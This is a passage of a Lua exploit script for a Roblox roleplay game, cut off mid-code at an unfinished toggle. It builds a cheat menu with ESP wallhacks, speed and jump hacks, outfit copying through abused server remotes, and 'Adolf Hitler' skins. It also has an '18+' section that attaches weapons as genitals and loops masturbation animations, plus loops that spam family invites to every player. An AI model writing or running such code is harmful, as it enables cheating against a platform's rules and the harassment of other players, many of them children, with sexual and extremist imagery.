            local screenPoint4, onScreen4 = currentCamera2:WorldToViewportPoint(head2.Position
              + Vector3.new(0, 2.7, 0))

            if onScreen4 then
              local v130 = humanoid18.Health / humanoid18.MaxHealth

              local textLabel2 = f8(13, 2, Color3.fromRGB(255 * (1 - v130), 255 * v130, 0))
              textLabel2.Text = math.floor(humanoid18.Health) .. " HP"
              textLabel2.Position = Vector2.new(
                screenPoint4.X - textLabel2.TextBounds.X / 2, screenPoint4.Y + 14
              )
              textLabel2.Visible = true

              table.insert(list6, textLabel2)
            end
          end
        end
      end
    end
  end)

  Tab:AddToggle({
    Name = "「 Players Skeleton 」",
    Default = false,
    Callback = function(value136) value23 = value136 end,
  })
  Tab:AddToggle({
    Name = "「 Players Name 」",
    Default = false,
    Callback = function(value137) value24 = value137 end,
  })
  Tab:AddToggle({
    Name = "「 Players HP 」",
    Default = false,
    Callback = function(value138) value25 = value138 end,
  })
  Tab:AddToggle({
    Name = "「 Red ESP 」",
    Default = false,
    Callback = function(value139)
      local function makeHighlight(p34)
        if p34 and p34:FindFirstChild("HumanoidRootPart") then
          local redESP = Instance.new("Highlight")
          redESP.Name = "RedESP"
          redESP.Adornee = p34
          redESP.FillColor = Color3.fromRGB(255, 0, 0)
          redESP.OutlineColor = Color3.fromRGB(0, 0, 0)
          redESP.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
          redESP.Parent = coreGui
        end
      end

      if value139 then
        for _, value140 in pairs(players:GetPlayers()) do
          if value140 ~= players.LocalPlayer then
            if value140.Character then
              makeHighlight(value140.Character)
            end

            value140.CharacterAdded:Connect(function(p35)
              if Tab.Toggles["Red ESP"].Value then
                makeHighlight(p35)
              end
            end)
          end
        end
      else
        for _, value141 in pairs(coreGui:GetChildren()) do
          if value141:IsA("Highlight") and value141.Name == "RedESP" then
            value141:Destroy()
          end
        end
      end
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Skin 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddParagraph("NOTE!", "New Skins Update Thanks to AntekWoszszek!")
  Tab:AddDropdown({
    Name = "History Skins (designer: AntekWoszszczczek):",
    Default = "",
    Options = {
      "Soviet Parade Honor Guard", "Adolf Hitler", "Joseph Stalin (Summer)", "Joseph Stalin",
      "Russian Military", "Joseph Pilsudski",
    },
    Callback = function(value142)
      local remotes2 = replicatedStorage:WaitForChild("Remotes")

      local function invokeServer3(p36)
        args = { p36 }
        remotes2:WaitForChild("Wear"):InvokeServer(unpack(args))
      end

      local function getChildren10()
        local localPlayer39 = players.LocalPlayer
        local v131 = localPlayer39.Character or localPlayer39.CharacterAdded:Wait()
        local wear = replicatedStorage.Remotes.Wear

        for _, value143 in pairs(v131:GetChildren()) do
          zxzxc = value143:GetAttribute("AssetId")

          if zxzxc then
            wear:InvokeServer(zxzxc)
            task.wait(0.8)
          end
        end
      end

      getChildren10()

      task.wait(0.7)

      for _, value144 in ipairs(({
        ["Soviet Parade Honor Guard"] = {
          118536406779730, 15021364705, 15021355462, 16105355696,
        },
        ["Adolf Hitler"] = {
          11239746088, 4316217088, 10921859516, 16184013489, 16184592736, 14899151967,
          14908167675, 14908173231, 14874157306, 14874139380, 14955417006,
        },
        ["Joseph Stalin (Summer)"] = {
          17445142384, 120661421599580, 4786863817, 122265100718580, 126885328997060,
          18440672984, 13895617178, 7074764, 17328278372, 83036664569432, 127355706606440,
        },
        ["Joseph Stalin"] = {
          17659733801, 125740357143095, 16112939546, 4786863817, 90508774599329, 14076202938,
        },
        ["Russian Military"] = {
          17444923689, 120661421599580, 139159664014920, 124529348795530, 15987386690,
          15987392677,
        },
        ["Joseph Pilsudski"] = {
          14998424781, 98436513420827, 13743105272, 4080162638, 4995497755, 14076202938,
          12330311832, 13462890800, 13569618532, 14678432527, 1424226224,
        },
      })[value142] or {}) do
        invokeServer3(value144)
        task.wait(1)
      end
    end,
  })
  Tab:AddDropdown({
    Name = "SCP Skins (designer: AntekWoszszczczek):",
    Default = "",
    Options = { "Cloud-9", "Nu-7", "E-11", "C.I.", "Eta-10", "S.D" },
    Callback = function(value145)
      local remotes3 = replicatedStorage:WaitForChild("Remotes")

      local function invokeServer4(p37)
        args = { p37 }
        remotes3:WaitForChild("Wear"):InvokeServer(unpack(args))
      end

      local function getChildren11()
        local localPlayer40 = players.LocalPlayer
        local v132 = localPlayer40.Character or localPlayer40.CharacterAdded:Wait()

        ddddc = replicatedStorage.Remotes.Wear

        for _, value146 in pairs(v132:GetChildren()) do
          zxzxc = value146:GetAttribute("AssetId")

          if zxzxc then
            ddddc:InvokeServer(zxzxc)
            task.wait(0.8)
          end
        end
      end

      getChildren11()

      task.wait(0.7)

      for _, value147 in ipairs(({
        ["Cloud-9"] = {
          10551267917, 6192981736, 6192983565, 18657457046, 80791950806860, 12383357842,
          13327087857, 16603970693, 7499448880, 7499442692, 17115008941, 17114995034,
          18505418001, 138824935436570, 15834711710, 11515963408, 15961368062,
        },
        ["Nu-7"] = {
          10551267917, 16271056264, 6192981736, 6192983565, 18657457046, 80791950806860,
          12383357842, 13327087857, 16603970693, 7499448880, 7499442692, 17115008941,
          17114995034, 18828895266, 17430994449, 13600740755, 9958477344, 15961368062,
        },
        ["E-11"] = {
          18642628074, 18657457046, 80791950806860, 12383357842, 13327087857, 16603970693,
          11515963408, 940828186,
        },
        ["C.I."] = {
          7480383200, 18505418001, 5170390923, 5161461677, 80791950806860, 12383357842,
          13327087857, 16603970693, 14952204288, 13862460626,
        },
        ["Eta-10"] = {
          18657457046, 80791950806860, 12383357842, 13327087857, 16603970693, 14527795635,
          7901972046, 1342894685, 4523936040,
        },
        ["S.D"] = {
          18759636287, 18657457046, 80791950806860, 12383357842, 13327087857, 16603970693,
          13603100880, 13603103554,
        },
      })[value145] or {}) do
        invokeServer4(value147)
        task.wait(1)
      end
    end,
  })
  Tab:AddDropdown({
    Name = "Meme Skins (designer: AntekWoszszczczek):",
    Default = "",
    Options = {
      "Golden TrollFace", "Delux Rock", "Bo Sinn", "Mickey Mouse (sus)", "Freak Bob",
      "Konon (1963-2025)",
    },
    Callback = function(value148)
      local remotes4 = replicatedStorage:WaitForChild("Remotes")

      local function invokeServer5(p38)
        args = { p38 }
        remotes4:WaitForChild("Wear"):InvokeServer(unpack(args))
      end

      local function getChildren12()
        asasd = players.LocalPlayer
        szxzx = asasd.Character or asasd.CharacterAdded:Wait()
        ddddc = replicatedStorage.Remotes.Wear

        for _, value149 in pairs(szxzx:GetChildren()) do
          zxzxc = value149:GetAttribute("AssetId")

          if zxzxc then
            ddddc:InvokeServer(zxzxc)
            task.wait(0.8)
          end
        end
      end

      getChildren12()

      task.wait(0.7)
      skins = {
        ["Golden TrollFace"] = { 13271314856, 2178906609, 4307509960 },
        ["Delux Rock"] = { 12451225178, 8998922811, 5231223671 },
        ["Bo Sinn"] = {
          6374467232, 5193622313, 12299883619, 16830658322, 17401807242, 16647841799,
          16647845700, 16647839692, 13895692779,
        },
        ["Mickey Mouse (sus)"] = {
          18265941623, 18265954265, 6069138311, 119319658122980, 18964656939, 6905334557,
        },
        ["Freak Bob"] = { 18440963919, 226948064, 17475516808 },
        ["Konon (1963-2025)"] = {
          13033117874, 10975301608, 14720386664, 17660929664, 14076202938,
        },
      }

      for _, value150 in ipairs(skins[value148] or {}) do
        invokeServer5(value150)
        task.wait(0.4)
      end
    end,
  })
  Tab:AddDropdown({
    Name = "Horror Skins (designed by Wojtes_BMW):",
    Default = "",
    Options = { "Jeff The Killer", "Black Eye", "Chucky", "Pennywise", "Terrifier", "Scream" },
    Callback = function(value151)
      local remotes5 = replicatedStorage:WaitForChild("Remotes")

      local function invokeServer6(p39)
        args = { p39 }
        remotes5:WaitForChild("Wear"):InvokeServer(unpack(args))
      end

      local function getChildren13()
        local localPlayer41 = players.LocalPlayer
        local v133 = localPlayer41.Character or localPlayer41.CharacterAdded:Wait()
        local wear2 = replicatedStorage.Remotes.Wear

        for _, value152 in pairs(v133:GetChildren()) do
          local assetId = value152:GetAttribute("AssetId")

          if assetId then
            wear2:InvokeServer(assetId)
            task.wait(0.8)
          end
        end
      end

      getChildren13()

      task.wait(0.7)

      for _, value153 in ipairs(({
        ["Jeff The Killer"] = {
          133835024489500, 80142632821053, 138995226702240, 14738607601, 18766113807,
        },
        ["Black Eye"] = { 122987998732170, 12163311814, 12876048513 },
        Chucky = { 72466957849040, 7493861040, 7493862899, 119240453879740 },
        Pennywise = { 17744620277, 4974346489, 4974360150, 16144852434 },
        Terrifier = { 137431636953341, 106768351310783, 114536935165540, 15255132990 },
        Scream = { 109813920830660, 138995226702241, 14742104860, 12876048513 },
      })[value151] or {}) do
        invokeServer6(value153)
        task.wait(0.41)
      end
    end,
  })
  Tab:AddSection({ Name = "「 Copy Skin 」" })

  players2 = players
  replicatedStorage2 = replicatedStorage
  localPlayer10 = players2.LocalPlayer
  value26 = nil
  RegisterDropdown((Tab:AddDropdown({
    Name = "「 Select Player 」",
    Default = "",
    Options = getgenv().SharedPlayersList,
    Callback = function(value154)
      value26 = value154
      getgenv().SharedChasingPlayer = value154
    end,
  })))

  function fireServer(p40)
    local v134 = p40.Character

    if not v134 then
      return
    end

    local bodyColors = v134:FindFirstChildOfClass("BodyColors")

    if not bodyColors then
      return
    end

    args = { bodyColors.HeadColor.Name }
    replicatedStorage2:WaitForChild("Remotes"):WaitForChild("ChangeBodyColor"):FireServer(
      unpack(args)
    )
  end

  function invokeServer(p41)
    args = { p41 }
    replicatedStorage2:WaitForChild("Remotes"):WaitForChild("Wear"):InvokeServer(unpack(args))
  end

  function RemoveAllItems()
    character = localPlayer10.Character

    if not character then
      return
    end

    if not character:FindFirstChildOfClass("Humanoid") then
      return
    end

    args = { { 0, 0, 0, 0, 0, 0 } }
    replicatedStorage2:WaitForChild("Remotes"):WaitForChild("ChangeCharacterBody"):InvokeServer(
      unpack(args)
    )
    local count3 = 0

    while count3 < 10 do
      remaining = {}
      count3 = count3 + 1

      for _, value155 in pairs(character:GetChildren()) do
        local assetId2 = value155:GetAttribute("AssetId")

        if assetId2 then
          table.insert(remaining, { obj = value155, id = assetId2 })
        end
      end

      if #remaining == 0 then
        break
      end

      for _, value156 in pairs(remaining) do
        replicatedStorage2.Remotes.Wear:InvokeServer(value156.id)
        task.wait(0.3)
      end

      task.wait(0.5)
      stillRemaining = 0

      for _, value157 in pairs(character:GetChildren()) do
        if value157:GetAttribute("AssetId") then
          stillRemaining = stillRemaining + 1
        end
      end

      if stillRemaining == 0 then
        break
      end
    end
  end

  function f18(p42)
    local humanoid19 = p42.Character and p42.Character:FindFirstChildOfClass("Humanoid")

    if not humanoid19 then
      return
    end

    local getAppliedDescription = humanoid19:GetAppliedDescription()
    clothingIds = {
      getAppliedDescription.Shirt, getAppliedDescription.Pants,
      getAppliedDescription.GraphicTShirt,
    }

    for _, value158 in ipairs(clothingIds) do
      if value158 ~= 0 then
        task.wait(1)
        invokeServer(value158)
      end
    end
  end

  function invokeServer2(p43)
    local humanoid20 = p43.Character and p43.Character:FindFirstChildOfClass("Humanoid")

    if not humanoid20 then
      return
    end

    local getAppliedDescription2 = humanoid20:GetAppliedDescription()
    args = {
      {
        getAppliedDescription2.Torso, getAppliedDescription2.RightArm,
        getAppliedDescription2.LeftArm, getAppliedDescription2.RightLeg,
        getAppliedDescription2.LeftLeg, getAppliedDescription2.Head,
      },
    }
    replicatedStorage2:WaitForChild("Remotes"):WaitForChild("ChangeCharacterBody"):InvokeServer(
      unpack(args)
    )
  end

  function findFirstChild5()
    if value26 then
      local findFirstChild44 = players2:FindFirstChild(value26)

      if findFirstChild44 then
        RemoveAllItems()
        getChildren4(findFirstChild44)
        task.wait(1)
        invokeServer2(findFirstChild44)
        f18(findFirstChild44)
        fireServer(findFirstChild44)
      end
    end
  end

  function getChildren4(p44)
    local v135 = p44.Character

    if not v135 then
      return
    end

    for _, value159 in pairs(v135:GetChildren()) do
      local assetId3 = value159:GetAttribute("AssetId")

      if assetId3 then
        invokeServer(assetId3)
        task.wait(1)
      end
    end
  end

  Tab:AddButton({ Name = "Copy Selected Player", Callback = function() findFirstChild5() end })
  Tab:AddSection({ Name = "「 18+ 」" })

  localPlayer11 = players.LocalPlayer
  v47 = false
  TablaGrip = { CFrame.new(0.5, -1.7, 0) * CFrame.Angles(math.rad(10), math.rad(51), 0) }
  BabyGrip = { CFrame.new(0.4, 0, 0) * CFrame.Angles(math.rad(10), math.rad(51), 0) }
  BabyHippoGrip = { CFrame.new(0, 0.6, 0.4) * CFrame.Angles(math.rad(143), 2.8, 23.9) }

  function isR15(p45)
    if p45.Character:FindFirstChildOfClass("Humanoid").RigType == Enum.HumanoidRigType.R15 then
      return true
    end

    return false
  end

  function fireServer2(p46, p47)
    v47 = true
    args = { "ClearAllTools" }
    replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(unpack(args))
    pickArgs = { "PickingTools", p46 }
    replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(pickArgs))

    for _, value160 in pairs(localPlayer11.Backpack:GetChildren()) do
      if value160.Name == p46 then
        value160.Parent = localPlayer11.Character

        if value160:IsDescendantOf(localPlayer11.Character) then
          value160.Grip = p47[1]
        else
          warn("Tool not found in character:", value160.Name)
        end
      end
    end

    while v47 do
      f19()
      task.wait(0)
    end
  end

  function f19()
    local humanoid21 = localPlayer11.Character:FindFirstChildWhichIsA("Humanoid")

    if not humanoid21 then
      return
    end

    local v136 = isR15(localPlayer11)

    local animation = Instance.new("Animation")
    animation.AnimationId = v136 and "rbxassetid://698251653" or "rbxassetid://72042024"

    local loadAnimation = humanoid21:LoadAnimation(animation)
    loadAnimation:Play()
    loadAnimation:AdjustSpeed(v136 and 0.7 or 0.65)
    loadAnimation.TimePosition = 0.5

    while loadAnimation and loadAnimation.TimePosition < (v136 and 0.7 or 0.65) do
      task.wait(0.1)
    end

    if loadAnimation then
      loadAnimation:Stop()
    end
  end

  function fireServer4()
    args = { "ClearAllTools" }
    replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(unpack(args))
    v47 = false
  end

  Tab:AddToggle({
    Name = "「 Masturbation FireX 」",
    Default = false,
    Callback = function(value161)
      if value161 then
        fireServer2("FireX", TablaGrip)
      else
        fireServer4()
      end
    end,
  })
  Tab:AddToggle({
    Name = "「 Masturbation BabyBoy 」",
    Default = false,
    Callback = function(value162)
      if value162 then
        fireServer2("BabyBoy", BabyGrip)
      else
        fireServer4()
      end
    end,
  })
  Tab:AddToggle({
    Name = "「 Masturbation BabyHippo 」",
    Default = false,
    Callback = function(value163)
      if value163 then
        fireServer2("BabyHippo", BabyHippoGrip)
      else
        fireServer4()
      end
    end,
  })
  Tab:AddDropdown({
    Name = "「 Custom D#ck 」",
    Default = "",
    Options = {
      "D#ck ShotGun", "D#ck Assault", "D#ck Glock", "D#ck Glock Brown", "D#ck Sword",
      "D#ck Rose", "D#ck GhostMeter", "D#ck Hammer",
    },
    Callback = function(value164)
      if value164 == "D#ck ShotGun" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "Shotgun" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGripPos = { Vector3.new(0.1, 1, -0.6) }

        for key4, value165 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value165:IsA("Tool") then
            value165.Parent = players.LocalPlayer.Character
            local gripPos = TablaGripPos[math.min(key4, #TablaGripPos)]

            if value165:IsDescendantOf(players.LocalPlayer.Character) then
              value165.GripPos = gripPos
            else
              warn("", value165.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Assault" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "Assault" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGripPos = { Vector3.new(0.8, 2, 1.2) }

        for key5, value166 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value166:IsA("Tool") then
            value166.Parent = players.LocalPlayer.Character
            local gripPos2 = TablaGripPos[math.min(key5, #TablaGripPos)]

            if value166:IsDescendantOf(players.LocalPlayer.Character) then
              value166.GripPos = gripPos2
            else
              warn("", value166.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Glock" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "Glock" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGripPos = { Vector3.new(0.3, 2, -0.53) }

        for key6, value167 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value167:IsA("Tool") then
            value167.Parent = players.LocalPlayer.Character
            local gripPos3 = TablaGripPos[math.min(key6, #TablaGripPos)]

            if value167:IsDescendantOf(players.LocalPlayer.Character) then
              value167.GripPos = gripPos3
            else
              warn("", value167.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Glock Brown" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "GlockBrown" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGripPos = { Vector3.new(0.3, 2, -0.53) }

        for key7, value168 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value168:IsA("Tool") then
            value168.Parent = players.LocalPlayer.Character
            local gripPos4 = TablaGripPos[math.min(key7, #TablaGripPos)]

            if value168:IsDescendantOf(players.LocalPlayer.Character) then
              value168.GripPos = gripPos4
            else
              warn("", value168.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Sword" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "SwordWood" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGrip = { CFrame.new(-1.5, -1.9, 0) * CFrame.Angles(math.rad(180), 3.1, 0) }

        for key8, value169 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value169:IsA("Tool") then
            value169.Parent = players.LocalPlayer.Character
            local grip = TablaGrip[math.min(key8, #TablaGrip)]

            if value169:IsDescendantOf(players.LocalPlayer.Character) then
              value169.Grip = grip
            else
              warn("", value169.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Rose" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "Roses" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.1)
        TablaGripPos = { Vector3.new(-1, -0.5, -1.5) }

        for key9, value170 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value170:IsA("Tool") then
            value170.Parent = players.LocalPlayer.Character
            local gripPos5 = TablaGripPos[math.min(key9, #TablaGripPos)]

            if value170:IsDescendantOf(players.LocalPlayer.Character) then
              value170.GripPos = gripPos5
            else
              warn("", value170.Name, "")
            end
          end
        end
      elseif value164 == "D#ck GhostMeter" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "GhostMeter" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.8)
        TablaGripPos = { Vector3.new(1.52, 1, -1) }

        for key10, value171 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value171:IsA("Tool") then
            value171.Parent = players.LocalPlayer.Character
            local gripPos6 = TablaGripPos[math.min(key10, #TablaGripPos)]

            if value171:IsDescendantOf(players.LocalPlayer.Character) then
              value171.GripPos = gripPos6
            else
              warn("", value171.Name, "")
            end
          end
        end
      elseif value164 == "D#ck Hammer" then
        args = { "ClearAllTools" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(args))
        args = { "PickingTools", "Hammer" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(args))
        wait(0.8)
        TablaGrip = { CFrame.new(1.5, -1.8, 0.3) * CFrame.Angles(math.rad(180), 0, 0) }

        for index3, value172 in ipairs(players.LocalPlayer.Backpack:GetChildren()) do
          if value172:IsA("Tool") then
            value172.Parent = players.LocalPlayer.Character
            local grip2 = TablaGrip[(index3 - 1) % #TablaGrip + 1]

            if value172:IsDescendantOf(players.LocalPlayer.Character) then
              value172.Grip = grip2
            else
              warn("", value172.Name, "")
            end
          end
        end
      end
    end,
  })
  Tab:AddButton({
    Name = "Gun to Your Head",
    Callback = function()
      args = { "ClearAllTools" }
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
        unpack(args)
      )
      wait(1)
      args = { "GlockBrown", "MagnumGolden" }
      replicatedStorage:WaitForChild("Remotes"):WaitForChild("GunEquip"):InvokeServer(
        unpack(args)
      )
      local v137 = { CFrame.new(-0.3, -0.3, 0) * CFrame.Angles(math.rad(0), 9.3, 0) }

      for key11, value173 in pairs(players.LocalPlayer.Backpack:GetChildren()) do
        if value173:IsA("Tool") then
          value173.Parent = players.LocalPlayer.Character
          local grip3 = v137[math.min(key11, #v137)]

          if value173:IsDescendantOf(players.LocalPlayer.Character) then
            value173.Grip = grip3
          else
            warn("", value173.Name, "")
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Hats 」" })
  Tab:AddDropdown({
    Name = "「 Hats With Sound 」",
    Default = "",
    Options = {
      "Brighteyes Bloxy Cola Hat", "Brighteyes Witches Brew Hat", "Telamons Chicken Suit",
    },
    Callback = function(value174)
      local v138 = ({
        ["Brighteyes Bloxy Cola Hat"] = 24114402,
        ["Brighteyes Witches Brew Hat"] = 305888394,
        ["Telamons Chicken Suit"] = 24112667,
      })[value174]

      if v138 then
        args = { v138 }
        replicatedStorage:WaitForChild("Remotes"):WaitForChild("Wear"):InvokeServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddDropdown({
    Name = "「 Valkyrie Helmets 」",
    Default = "",
    Options = {
      "Valkyrie Helm", "Valkyrie Shine Time", "Blackvalk", "Emerald Valkyrie", "Ice Valkyrie",
    },
    Callback = function(value175)
      local v139 = ({
        ["Valkyrie Helm"] = 1365767,
        ["Valkyrie Shine Time"] = 1180433861,
        Blackvalk = 124730194,
        ["Emerald Valkyrie"] = 2830437685,
        ["Ice Valkyrie"] = 4390891467,
      })[value175]

      if v139 then
        args = { v139 }
        replicatedStorage:WaitForChild("Remotes"):WaitForChild("Wear"):InvokeServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddSection({ Name = "「 Box 」" })
  Tab:AddDropdown({
    Name = "「 Custom Meme Skin 」",
    Default = "",
    Options = {
      "Rowan Atkinson Gta San", "BIG-Shocked-Cat-Suit", "cow", "Bingo Cat",
      "Sorry ure Not a Sigma", "Ninja Low Taper", "Messi Meme", "Trans Skibidi Toilet",
      "Very Stupid Dog", "Alien Cat", "Weird Flamingo", "FreakBob", "Eye Rah",
    },
    Callback = function(value176)
      local v140 = ({
        ["Rowan Atkinson Gta San"] = 116402119240980,
        ["BIG-Shocked-Cat-Suit"] = 18752680390,
        cow = 85625404668612,
        ["Bingo Cat"] = 139201938342970,
        ["Sorry ure Not a Sigma"] = 17340267926,
        ["Ninja Low Taper"] = 109436770624970,
        ["Messi Meme"] = 18573595009,
        ["Trans Skibidi Toilet"] = 98307487515780,
        ["Very Stupid Dog"] = 18890105692,
        ["Alien Cat"] = 102716512580820,
        ["Weird Flamingo"] = 17263434058,
        FreakBob = 86848374418738,
        ["Eye Rah"] = 104061352253700,
      })[value176]

      if v140 then
        args = { v140 }
        replicatedStorage:WaitForChild("Remotes"):WaitForChild("Wear"):InvokeServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddDropdown({
    Name = "「  Custom Horror Skin 」",
    Default = "",
    Options = {
      "Jeft The Killer NightMare", "Locked in alien", "Scary Monster", "terrifying Monster",
      "Yellow Boy", "Very Scary Girl", "Weird Scary Dark Girl", "Scary Stick Boy",
      "A jump with fish-shaped teeth", "CaseOh",
    },
    Callback = function(value177)
      local v141 = ({
        ["Jeft The Killer NightMare"] = 85901474083461,
        ["Locked in alien"] = 72288004345481,
        ["Scary Monster"] = 18838943375,
        ["terrifying Monster"] = 116049312535590,
        ["Yellow Boy"] = 111996080812170,
        ["Very Scary Girl"] = 106715720963490,
        ["Weird Scary Dark Girl"] = 131341742032120,
        ["Scary Stick Boy"] = 87859729921468,
        ["A jump with fish-shaped teeth"] = 18736808278,
        CaseOh = 87025677280527,
      })[value177]

      if v141 then
        args = { v141 }
        replicatedStorage:WaitForChild("Remotes"):WaitForChild("Wear"):InvokeServer(
          unpack(args)
        )
      end
    end,
  })
  Tab:AddDropdown({
    Name = "「 Custom Eltoria RX750 」",
    Default = "",
    Options = { "White", "Yellow", "Red", "Black" },
    Callback = function(value178)
      local remotes6 = replicatedStorage:WaitForChild("Remotes")
      local v142 = {
        White = 4435389917,
        Yellow = 4332375148,
        Red = 4506965901,
        Black = 4585144193,
      }

      if v142[value178] then
        args = { v142[value178] }
        remotes6:WaitForChild("Wear"):InvokeServer(unpack(args))
      end
    end,
  })
  Tab:AddSection({ Name = "Box V2" })
  Tab:AddDropdown({
    Name = " (V2) Custom Horror Skins:",
    Default = "",
    Options = {
      "Jeff The Killer", "Siren Head", "Smile Dog", "Mario Victim 1", "Jermas Eyes", "SCP-096",
      "Scary Girl", "AYUWOKI", "Eyes", "Phen-228",
    },
    Callback = function(value179)
      local remotes7 = replicatedStorage:WaitForChild("Remotes")
      local v143 = {
        ["Jeff The Killer"] = 14502327402,
        ["Siren Head"] = 15133314794,
        ["Smile Dog"] = 14761007249,
        ["Mario Victim 1"] = 14732524763,
        ["Jermas Eyes"] = 14817978441,
        ["SCP-096"] = 14952594200,
        ["Scary Girl"] = 14567023223,
        AYUWOKI = 17215935156,
        Eyes = 14701936208,
        ["Phen-228"] = 17289564307,
      }

      if v143[value179] then
        args = { v143[value179] }
        remotes7:WaitForChild("Wear"):InvokeServer(unpack(args))
      end
    end,
  })
  Tab:AddDropdown({
    Name = "(V2) Custom Meme Skin:",
    Default = "",
    Options = {
      "cashOh Bro", "Nikocado Avocado", "Shrek", "Arab WallTuh", "Sigma Dog", "Black Man",
      "Socked Guy", "Sussy Dog", "Dog Meme", "Looksmaxing", "Dr cheatson", "Pig Explosion",
      "Tyler", "Kai cenat", "Chipi chipi Cat", "Super Idol", "Ronaldo",
    },
    Callback = function(value180)
      local remotes8 = replicatedStorage:WaitForChild("Remotes")
      local v144 = {
        ["cashOh Bro"] = 17040765338,
        ["Nikocado Avocado"] = 15036970502,
        Shrek = 15105007162,
        ["Arab WallTuh"] = 14605941742,
        ["Sigma Dog"] = 17198646013,
        ["Black Man"] = 17378489658,
        ["Socked Guy"] = 14952570512,
        ["Sussy Dog"] = 17253063048,
        ["Dog Meme"] = 14753332139,
        Looksmaxing = 17803036342,
        ["Dr cheatson"] = 18254304785,
        ["Pig Explosion"] = 17678916331,
        Tyler = 17327750447,
        ["Kai cenat"] = 15588677056,
        ["Chipi chipi Cat"] = 15696360871,
        ["Super Idol"] = 15228571817,
        Ronaldo = 14967090040,
      }

      if v144[value180] then
        args = { v144[value180] }
        remotes8:WaitForChild("Wear"):InvokeServer(unpack(args))
      end
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Troll 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 SpeedWalk/JumpPower 」" })
  Tab:AddSlider({
    Name = "「 SpeedWalk 」",
    Min = 16,
    Max = 350,
    Default = 5,
    Color = Color3.fromRGB(255, 255, 255),
    Increment = 10,
    ValueName = "Speed",
    Callback = function(value181)
      players.LocalPlayer.Character.Humanoid.WalkSpeed = value181
    end,
  })
  Tab:AddSlider({
    Name = "「 JumpPower 」",
    Min = 50,
    Max = 350,
    Default = 5,
    Color = Color3.fromRGB(255, 255, 255),
    Increment = 10,
    ValueName = "Jump",
    Callback = function(value182)
      players.LocalPlayer.Character.Humanoid.JumpPower = value182
    end,
  })
  Tab:AddSection({ Name = "「 Family Controls 」" })

  roles = { "Family", "Parent", "Adopted", "Teen", "Guardian", "Child", "Grandparent" }
  delayTime = 0
  v40 = false
  replicatedStorage2 = replicatedStorage
  SetFamilyRole = replicatedStorage2:WaitForChild("Remotes"):WaitForChild("SetFamilyRole")

  function f20()
    task.spawn(function()
      while v40 do
        for _, value183 in ipairs(roles) do
          if not v40 then
            break
          end

          SetFamilyRole:FireServer(value183)
          task.wait(delayTime)
        end
      end
    end)
  end

  Tab:AddToggle({
    Name = "「Auto Role Switch 」",
    Default = false,
    Callback = function(value184)
      v40 = value184

      if v40 then
        f20()
      end
    end,
  })
  players2 = players
  replicatedStorage2 = replicatedStorage
  localPlayer10 = players2.LocalPlayer
  InvitePlayerToFamily = replicatedStorage2:WaitForChild("Remotes")
    :WaitForChild("InvitePlayerToFamily")
  v40 = false
  delayTime = 0

  function InviteAllPlayersLoop()
    task.spawn(function()
      while v40 do
        for _, value185 in pairs(players2:GetPlayers()) do
          if not v40 then
            break
          elseif value185 ~= localPlayer10 then
            InvitePlayerToFamily:FireServer(value185.UserId, "FamilyInviteMenu")
          end
        end

        task.wait(delayTime)
      end
    end)
  end

  Tab:AddButton({
    Name = "Create Family ( u need this!)",
    Callback = function()
      CreateFamily = replicatedStorage.Remotes.CreateFamily
      CreateFamily:FireServer()
    end,
  })
  Tab:AddToggle({
